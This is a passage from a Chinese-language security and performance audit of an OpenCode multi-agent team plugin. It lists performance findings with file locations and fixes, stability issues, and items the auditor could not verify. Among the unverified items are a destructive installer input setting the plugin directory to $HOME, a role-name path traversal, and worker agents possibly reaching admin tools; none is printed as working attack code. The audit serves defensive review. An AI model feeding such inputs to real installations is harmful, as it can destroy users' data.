- 对显式 `files` 也复用同样的项目内 `file://` 校验和大小限制。

### PERF-04 [P2] idle hook 每次全量读取会话，并可能触发额外模型调用

**位置**
- `packages/opencode/src/memory-hooks.ts:245-274`（每个 idle：`ctx.session.context` 全量、`readReviewed`、最多 3 次 `enqueue`、`readEntries`）
- `packages/opencode/src/memory-maintenance.ts:66-85`（`messages.slice(-30)` 之前已加载完整会话）
- `packages/opencode/src/memory-maintenance.ts:173-304`（多次 `readQueue`/`writeQueue`；`generate` 用 16k 对话 + 20k 记忆提示；失败时 `ctx.session.prompt` 触发额外 turn）
- `packages/opencode/src/memory-store.ts:568-616`（每次 `enqueue` 都 read-modify-write queue）

**问题**
`experimental.idle` 在每个 session 每次空闲时触发；代码先加载完整会话，再截取最近 30 条。enqueue 最多 3 次，每次锁内读写 queue；`runMaintenance` 又读 queue 并可能调用 `ctx.experimental.generate.text` 或 `ctx.session.generate`，使用该 session 的模型进行一次额外的生成。失败时还会向 session 发送 fallback prompt，产生额外模型轮次。

**影响**
长会话下 idle 的 CPU/IO 随历史增长；后台模型调用带来未显式计费的 token 成本和延迟；queue 多次写入在多 worker 同时 idle 时会排队；fallback 可能造成周期性额外 turn。

**修复建议**
- 用增量游标（最后消息 ID/时间）而不是全量 context；只在有新消息时 enqueue。
- 合并 enqueue 为一次 queue read-modify-write；对 queue 使用项目级缓存/事务。
- 对 maintenance 生成加节流（每 session 最短间隔、每日上限）、模型/超时/输出上限；失败时不要无条件 prompt，可只保留队列并退避。
- 监控 maintenance 的 token 成本；提供开关。

### PERF-05 [P3] `team_wait` 串行轮询，且无 sessionID 的 role 永远不会完成

**位置**
- `packages/opencode/src/tools.ts:730-773`

**问题**
每轮轮询对每个 session 顺序 `await liveStatus`（内部 `ctx.session.get`）；默认 2 秒轮询，最多 30 分钟。若选中的 role 没有 `sessionID`，代码只写 `"no sessionID"`，不计入 `finished`，因此永远等到 timeout（默认 1,800,000 ms）。`liveStatus` 的错误也只会让该 role 停在 `"error ..."`，不会完成。

**影响**
多角色/慢 RPC 时轮询间隔被拉长；一个未 spawn 的 role 会让 `team_wait` 挂满默认 30 分钟，占用工具调用和会话。

**修复建议**
- 每轮用 `Promise.all` 并行获取 live status，或批量 API。
- 对无 `sessionID`、session 不存在、持续错误的 role 立即返回明确错误/`skipped`，不要等待。
- 降低默认 timeout 或要求显式指定；在等待开始前先校验所有选中 role 都有可用 session。

### PERF-06 [P3] 事件处理和状态同步产生写放大与 O(N) 指令注入

**位置**
- `packages/opencode/src/index.ts:168-222`（每个 execution/idle/permission/form 事件：读 state、写 state + SESSION_STATE、注入 instruction）
- `packages/opencode/src/state-sync.ts:28-55`（每次 tool sync 遍历所有 session 逐个 `instructions.entry.put`）
- `packages/core/src/state.ts:184-194`（每次 publish 全量重写 SESSION_STATE.md）
- `packages/opencode/src/tools.ts:622`、`663`（spawn 两次 sync）

**问题**
每个 worker turn 至少产生 `session.execution.started`、`session.execution.succeeded`、`session.idle` 事件，每个事件都读/写 state 和 SESSION_STATE，并注入该 session 的 instructions。非团队 session 的事件也会先读 state 再发现不匹配。`saveAndPublish` 每次 tool 调用对 N 个 session 顺序 RPC；`team_spawn` 调用两次。

**影响**
多 worker 项目中写放大明显（N 个 worker × 每 turn 3+ 事件），状态文件/SESSION_STATE 频繁重写，instruction RPC 排队；对磁盘/网络文件系统和 host RPC 都有成本。

**修复建议**
- 在内存中维护 sessionID → TeamSession 索引，先判断事件是否相关，再读 state。
- 对状态写做 debounce/合并（例如同一 session 的 started/succeeded 合并）；只在内容变化时 publish。
- `saveAndPublish` 只注入状态发生变化的 session，或批量/并行 RPC（注意顺序）。
- 减少 spawn 的重复 sync（第一次发布后第二次只更新变化）。

### PERF-07 [P3] snapshot / tidy batch / lock map 没有回收，长时间运行会持续增长

**位置**
- `packages/opencode/src/memory-store.ts:98-114`（`readBatches` 每次 undo 读取所有 batch JSON）
- `packages/opencode/src/memory-store.ts:145-165`（`lock` 的 `finally` 不删除 map 条目）
- `packages/opencode/src/memory-store.ts:379-396`（每个 session 一个 snapshot，从不清理）
- `packages/opencode/src/memory-hooks.ts:36`、`203-209`（`injectionLocks` 每个 root+session 永久保留）
- `packages/opencode/src/logger.ts:15`（日志队列 Map）

**问题**
长期运行的 OpenCode server 会跨多个项目/很多 session：`ensureLocks`/`writeLocks`/`injectionLocks`/logger queue 的 key 只增不减；snapshots 每个 session 一个 JSON，团队清理/会话删除后不回收；tidy batch 每个带删除的 tidy 生成一个 JSON，undo 需要扫描全部。单条数据很小，但项目/会话数量大时是稳定增长。

**影响**
长生命周期进程的内存/磁盘缓慢增长；undo 延迟随 batch 数线性增长；对多项目服务器更明显。不是急性问题，但缺少保留策略。

**修复建议**
- `lock` 的 `finally` 在 tail 完成且 map 仍指向该 tail 时 `delete`；`injectionLocks` 同理。
- snapshot 在 cleanup/session 删除时清理，或加 TTL/数量上限。
- tidy batch/archive 加保留上限（例如每 scope 最近 50 个 batch），undo 只读索引。
- logger queue 在空闲时清理；当前每项目一个 key，影响较小。

### PERF-08 [P3] `team_migrate` 同步全量读取 legacy 文件，阻塞事件循环

**位置**
- `packages/opencode/src/tools.ts:1434`（`readFileSync(source, "utf8")` + `JSON.parse`）

**问题**
`team_migrate` 是管理员命令，但用同步 IO 读取任意项目内 legacy JSON；文件大小没有上限。`JSON.parse` 和后续 session 循环都在主线程执行。迁移一次通常不大，但损坏/恶意的大文件可以造成明显阻塞。

**影响**
事件循环阻塞，影响同进程的所有 OpenCode 会话；大文件还可能造成内存峰值。

**修复建议**
- 改用 `readFile` + 大小上限（例如 5MB），在解析前 `stat` 检查。
- 对 migration 的 `sessions` 数量、字段长度做上限；失败时返回可操作的错误，不阻塞主流程。
- 迁移放在 setup 之外或异步执行，避免阻塞请求。

## 范围外重要发现（附录）

以下问题更偏稳定性/测试，未在正文按安全/性能定级，但值得 Chief 转交：

1. **`team_verify` / `team_merge` 命令不响应取消信号**：`runCommand` 没有接收 `context.signal`，`exec` 的 `timeout` 只覆盖自身；用户停止工具后命令可能继续运行，且角色 × 命令数 × 30 分钟上限可形成很长的后台任务（`git.ts:85-96`、`tools.ts:955-962`、`1060-1065`）。
2. **tool 写入绕过 `updateTeamState` 队列**：事件使用 `updateTeamState` 串行化，但 `team_mark`/`team_send`/`team_spawn` 通过 `markSession`/`writeTeamState` 直接写；与事件并发时可能丢失更新（`state.ts:63-75`、`84-111`；`tools.ts:1357-1367`；`state-sync.ts:34-35`）。
3. **live-test 期望已废弃的 agent 文件**：`scripts/live-test.mjs:243` 检查 `.opencode/agents/<agent>.md`，但当前文档/实现已改为运行时 `ctx.agent.transform`，不生成文件；`pnpm test:live --with-model` 可能因此误报（未运行，见未验证项）。
4. **`updateTeamState` 静默吞掉 state 读取错误**：`state.ts:90-96` 在 state 损坏时直接返回 `undefined`，事件状态更新静默丢失；建议记录日志/上报，而不是静默失败。

## 未验证项

1. **worker 是否真的能看到 `team_*` 工具（SEC-02 的关键前提）**：静态证据是 `ctx.tool.transform` 为 location 级全局注册，agent 只通过 permissions 过滤，worker 权限包含 `*: allow`；未在真实 OpenCode 2.5.1 server 上动态验证。验证方法：创建 backend 会话，让模型调用 `team_status`/`team_verify`，或用探针插件在 worker 会话调用 `ctx.tool.list()`；同时在真实 host 上确认 `ctx.permission.assert` 对 `*: allow` 的求值行为。
2. **SEC-01 的真实 host 变体**：POC 使用真实 tool 代码 + mock Ctx；真实 host 中 `ensureRoleAgent` 对 role `..` 的行为可能不同，但 `agent: "chief"` 可走 custom-agent 早退；仍建议在隔离临时项目用真实 `opencode` server 复现后再修复验证。
3. **`/team-init` 端到端 <1s**：只测了组件（workspace ~7ms），未在真实 host 计时；当前安装的 OpenCode v2.3.2 与 `@opencode/plugin@2.5.1` 不匹配，无法可靠跑 live/e2e。
4. **`pnpm test:live`**：未运行（同上 host 版本问题；且 live-test 对 agent 文件的断言可能已过时）。
5. **符号链接行为**：SEC-05 的 POC 在 macOS/本地 APFS 上完成；Windows junction、网络文件系统、不同 umask 未验证。
6. **附件/长会话规模**：未测量真实 `ctx.session.context` 在数百 MB 级会话下的内存；未统计常见图片/文档的实际大小分布。
7. **idle maintenance 的模型成本**：只做了代码路径审查，未统计额外 token 数/延迟；需要在真实 provider 上采样。
8. **SEC-06 的真实 host 操作**：POC 使用 mock Ctx 和真实 git；真实 `ctx.session.move`/`permission.reply` 对跨项目 session 的具体行为未验证。
9. **安装脚本破坏性行为**：未执行 `OH_MY_TEAM_PLUGIN_DIR=$HOME` 等危险输入；仅代码审查。
10. **文件权限**：只观察了默认 umask 022 的结果；不同部署方式（容器、共享目录）未测。

## 已验证 / 无发现项

- 日志未发现 token/凭据写入：`logger.ts` 只序列化 level/message/data/error 的 name/message/stack/cause；会写入项目绝对路径、sessionID、agentID（见 SEC-10 的隐私残余风险）。
- `git` 调用使用 `execFile` + argv 数组（`git.ts:15-25`），未发现 git 命令的 shell 拼接注入；`runCommand` 是唯一的 shell 字符串入口（SEC-04）。
- 依赖 `@opencode/plugin` 精确固定为 `2.5.1`（`packages/opencode/package.json`），CI 使用 `--frozen-lockfile`；供应链风险主要在安装脚本/Actions 标签（SEC-09）。
- 现有测试覆盖了 state 原子写、并发 `updateTeamState`、memory 注入/撤销、worktree 创建等 67 个用例，但未覆盖本报告的 worker 工具授权、role path traversal、cleanup 路径、pinned 超限、shell 命令权限等场景。
